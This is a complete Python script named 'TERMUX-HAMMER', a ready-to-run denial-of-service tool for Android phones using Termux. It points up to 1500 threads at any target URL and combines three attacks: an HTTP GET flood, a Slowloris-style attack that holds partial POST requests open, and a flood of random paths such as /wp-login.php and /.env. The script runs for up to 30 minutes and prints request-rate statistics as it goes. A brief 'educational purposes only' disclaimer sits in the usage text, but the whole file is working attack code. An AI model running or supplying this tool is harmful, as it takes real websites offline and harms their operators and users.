#!/data/data/com.termux/files/usr/bin/python3
"""
TERMUX DDoS - Optimized for Android Termux
No root required, works on mobile data/WiFi
"""

import sys
import os
import socket
import random
import time
import threading
from concurrent.futures import ThreadPoolExecutor

# Check if running in Termux
if not os.path.exists('/data/data/com.termux'):
    print("[!] This script is designed for Termux only!")
    sys.exit(1)

class TermuxDDoS:
    def __init__(self, target, threads=1000, duration=300):
        self.target = target
        self.host = target.replace('http://', '').replace('https://', '').split('/')[0]
        self.threads = min(threads, 1500)  # Limit for mobile
        self.duration = duration
        self.attack_active = True
        
        # Mobile-optimized settings
        self.user_agents = [
            'Mozilla/5.0 (Linux; Android 10; SM-G973F) AppleWebKit/537.36',
            'Mozilla/5.0 (Linux; Android 11; Redmi Note 9 Pro) AppleWebKit/537.36',
            'Dalvik/2.1.0 (Linux; U; Android 9; SM-G960F Build/PPR1.180610.011)'
        ]
        
        self.referers = [
            'https://www.google.com',
            'https://m.facebook.com',
            'https://mobile.twitter.com',
            'https://www.bing.com'
        ]
        
        # For socket attack
        self.socket_pool = []
        self.requests_sent = 0
        self.errors = 0
        
        print(f"""
╔════════════════════════════════════════╗
║        TERMUX-HAMMER ACTIVATED         ║
║      Mobile DDoS - No Root Required    ║
║                                        ║
║  Target: {self.host[:30]:<30}║
║  Threads: {self.threads:<10}               ║
║  Duration: {self.duration}s              ║
╚════════════════════════════════════════╝
        """)
    
    def create_socket(self):
        """Create and connect socket"""
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(3)
            sock.connect((self.host, 80))
            return sock
        except:
            return None
    
    def http_flood(self):
        """HTTP GET flood optimized for mobile"""
        while self.attack_active:
            try:
                # Simple socket connection (lightweight)
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(2)
                sock.connect((self.host, 80))
                
                # Craft HTTP request
                request = f"GET / HTTP/1.1\r\n"
                request += f"Host: {self.host}\r\n"
                request += f"User-Agent: {random.choice(self.user_agents)}\r\n"
                request += f"Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\n"
                request += f"Accept-Language: en-US,en;q=0.5\r\n"
                request += f"Accept-Encoding: gzip, deflate\r\n"
                request += f"Connection: keep-alive\r\n"
                request += f"Cache-Control: max-age=0\r\n"
                request += f"Upgrade-Insecure-Requests: 1\r\n"
                request += "\r\n"
                
                sock.send(request.encode())
                sock.close()
                
                self.requests_sent += 1
                
            except:
                self.errors += 1
    
    def slow_mobile(self):
        """Mobile-optimized slow attack"""
        while self.attack_active:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(10)
                sock.connect((self.host, 80))
                
                # Partial request (Slowloris style)
                request = f"POST /login HTTP/1.1\r\n"
                request += f"Host: {self.host}\r\n"
                request += f"User-Agent: {random.choice(self.user_agents)}\r\n"
                request += f"Content-Length: 1000000\r\n"
                request += f"Content-Type: application/x-www-form-urlencoded\r\n"
                
                sock.send(request.encode())
                
                # Keep connection alive
                start = time.time()
                while time.time() - start < 60 and self.attack_active:
                    time.sleep(random.uniform(5, 15))
                    sock.send(f"X-Header-{random.randint(1,1000)}: {random.randint(1,10000)}\r\n".encode())
                
                sock.close()
                
            except:
                pass
    
    def random_path_attack(self):
        """Attack random paths"""
        paths = [
            '/', '/wp-login.php', '/admin', '/index.php',
            '/api/v1/users', '/search', '/contact',
            '/wp-admin', '/config.php', '/.env'
        ]
        
        while self.attack_active:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(2)
                sock.connect((self.host, 80))
                
                path = random.choice(paths)
                request = f"GET {path}?id={random.randint(1,100000)} HTTP/1.1\r\n"
                request += f"Host: {self.host}\r\n"
                request += f"User-Agent: {random.choice(self.user_agents)}\r\n"
                request += f"Referer: {random.choice(self.referers)}\r\n"
                request += "\r\n"
                
                sock.send(request.encode())
                sock.close()
                
                self.requests_sent += 1
                
            except:
                self.errors += 1
    
    def start_attack(self):
        """Start all attack vectors"""
        print("[+] Starting mobile-optimized attack...")
        print("[+] Press Ctrl+C to stop\n")
        
        start_time = time.time()
        
        # Start threads
        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            # Distribute threads among attack methods
            for _ in range(self.threads // 3):
                executor.submit(self.http_flood)
            
            for _ in range(self.threads // 3):
                executor.submit(self.random_path_attack)
            
            for _ in range(self.threads // 3):
                executor.submit(self.slow_mobile)
            
            # Monitor and display stats
            last_print = time.time()
            while time.time() - start_time < self.duration:
                time.sleep(1)
                
                if time.time() - last_print >= 5:
                    elapsed = time.time() - start_time
                    rps = self.requests_sent / elapsed if elapsed > 0 else 0
                    
                    print(f"\r[+] Active: {int(elapsed)}s | "
                          f"Requests: {self.requests_sent} | "
                          f"RPS: {rps:.1f} | "
                          f"Errors: {self.errors}", end='')
                    
                    last_print = time.time()
            
            # Stop attack
            self.attack_active = False
        
        # Final stats
        print(f"\n\n{'='*50}")
        print("ATTACK COMPLETE")
        print(f"{'='*50}")
        print(f"Total Requests: {self.requests_sent:,}")
        print(f"Total Errors: {self.errors:,}")
        print(f"Duration: {self.duration}s")
        print(f"Average RPS: {self.requests_sent/self.duration:.1f}")
        print(f"{'='*50}")

def check_dependencies():
    """Check and install required packages"""
    try:
        import socket
        import threading
        print("[+] Dependencies OK")
    except ImportError as e:
        print(f"[!] Missing dependency: {e}")
        print("[+] Installing...")
        os.system("pkg install python -y")
        print("[+] Please run again")
        sys.exit(1)

def main():
    # Check dependencies
    check_dependencies()
    
    if len(sys.argv) < 2:
        print("""
╔════════════════════════════════════════╗
║        TERMUX-HAMMER v1.0              ║
║     Mobile DDoS for Android Termux     ║
╚════════════════════════════════════════╝

Usage: python3 termux_ddos.py <target> [threads] [duration]
Example: python3 termux_ddos.py http://example.com 1000 300

Default: 1000 threads, 300 seconds (5 minutes)

⚠️ WARNING: For educational purposes only!
⚠️ Don't attack without permission!
        """)
        sys.exit(1)
    
    target = sys.argv[1]
    if not target.startswith('http'):
        target = 'http://' + target
    
    threads = int(sys.argv[2]) if len(sys.argv) > 2 else 1000
    duration = int(sys.argv[3]) if len(sys.argv) > 3 else 300
    
    # Limit for mobile devices
    threads = min(threads, 1500)
    duration = min(duration, 1800)  # Max 30 minutes
    
    # Start attack
    attacker = TermuxDDoS(target, threads, duration)
    
    try:
        attacker.start_attack()
    except KeyboardInterrupt:
        print("\n\n[!] Attack stopped by user")
        attacker.attack_active = False

if __name__ == "__main__":
    main()